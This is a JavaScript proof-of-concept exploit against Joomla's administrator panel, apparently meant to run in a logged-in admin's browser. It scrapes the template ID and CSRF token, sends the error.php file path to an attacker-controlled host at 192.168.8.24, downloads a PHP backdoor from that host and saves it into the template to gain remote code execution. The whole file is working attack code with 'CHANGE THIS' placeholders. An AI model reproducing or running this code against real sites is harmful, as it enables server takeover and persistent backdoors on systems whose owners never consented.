function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (TEMPLATE ID; CSRF)
  return await getTokens(joomlaUriPathTemplate)
    .then(result => {
      displayLogMsg('Template ID: ' + templateId);
      displayLogMsg('CSRF token: ' + csrfToken);
      // CONSTRUCT EDIT TEMPLATE URI (EDIT ERROR.PHP)
      const joomlaUriPathTemplateEdit = joomlaUriPathWebRoot + 'administrator/index.php?option=com_templates&view=template&id=' + templateId + '&file=L2Vycm9yLnBocA%3D%3D&isMedia=0';
      displayLogMsg('CONSTRUCTED EDIT TEMPLATE URI');
      // GET CONTENT (TEMPLATE; FILENAME)
      getContent(joomlaUriPathTemplateEdit)
        .then(result => {
          // GET BACKDOOR CODE AND UPDATE TEMPLATE WITH IT
          //   EXFILTRATE JFORMFILENAME (CONTAINS PATH TO ERROR.PHP, REQUIRED FOR RCE)
          displayLogMsg('jformFilename: ' + jformFilename);
          getReponseBody(phpBdUri + '?' + encodeURIComponent(jformFilename))
            .then(phpBd => updateTemplateWithBd(joomlaUriPathTemplateEdit, phpBd, textTemplateContent, csrfToken, templateId, jformFilename));
        });
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      templateId = responseBody.match(/option=com_templates&amp;view=template&amp;id=(\d+)&amp;file=([^"]*?)"/)[1];
      csrfToken = responseBody.match(/"csrf.token":"([^"]*?)"/)[1];
    });
}
async function getContent(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      textTemplateContent = responseBody.match(/<textarea name="jform\[source\]".*">([\s\S]*)<\/textarea>/)[1];
      jformFilename = responseBody.match(/id="jform_filename"[\s\S]*value="(\/[^"]*?)"/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function updateTemplateWithBd(inputJoomlaUriPathTemplateEdit, inputPhpBd, inputTextTemplateContent, inputCsrfToken, inputTemplateId, inputJformFilename) {
  const requestBodyData = new URLSearchParams({
    'isMedia': '0',
    'jform[source]': inputPhpBd + decodeTextareaEntity(inputTextTemplateContent),
    'task': 'template.save',
    [inputCsrfToken]: '1',
    'jform[extension_id]': inputTemplateId,
    'jform[filename]': inputJformFilename
  });
  displayLogMsg('SENDING REQUEST (UPDATE TEMPLATE WITH BACKDOOR)');
  fetch(inputJoomlaUriPathTemplateEdit, {
    method: 'POST',
    body: requestBodyData
  })
    .then(response => response.text().then(data => {
      displayLogMsg('   RESPONSE: ' + response.status);
      window.location.replace(joomlaUriPathDashboard);
    }));
}
function decodeTextareaEntity(inputContent) {
  const htmlElementTextarea = document.createElement('textarea');
  htmlElementTextarea.innerHTML = inputContent;
  return htmlElementTextarea.value;
}
// HARDCODED VALUES
const phpBdUri = 'http://192.168.8.24/bd.txt';   // !!! CHANGE THIS !!!
const joomlaUriPathWebRoot = '/';                // !!! CHANGE THIS !!!
const joomlaUriPathTemplate = joomlaUriPathWebRoot + 'administrator/index.php?option=com_templates&view=templates&client_id=0';
const joomlaUriPathDashboard = joomlaUriPathWebRoot + 'administrator/index.php';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
